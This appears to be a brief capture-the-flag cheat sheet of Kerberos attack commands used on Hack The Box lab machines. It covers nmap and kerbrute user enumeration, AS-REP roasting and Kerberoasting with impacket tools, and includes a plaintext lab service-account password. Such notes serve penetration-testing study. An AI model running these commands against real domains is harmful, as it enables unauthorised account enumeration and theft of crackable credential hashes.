


# Walkthrough

## Enumerate users
`nmap -p 88 --script krb5-enum-users --script-args krb5-enum-users.realm='domain.com' 10.10.10.179`


impacket-GetNPUsers htb.local/ -dc-ip 10.10.10.161 -request
impacket-GetNPUsers -dc-ip 10.10.10.175 -no-pass EGOTISTICAL-BANK.local/fsmith
impacket-GetNPUsers htb.local/svc-alfresco -no-pass -dc-ip 10.10.10.161

impacket-GetUserSPNs active.htb/svc_tgs:GPPstillStandingStrong2k18 -dc-ip 10.10.10.100 -request
if clock skew too great → ntpdate 10.10.10.100

Kerbrute
/home/kali/go/bin/kerbrute userenum -d EGOTISTICAL-BANK.LOCAL /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt --dc 10.10.10.175
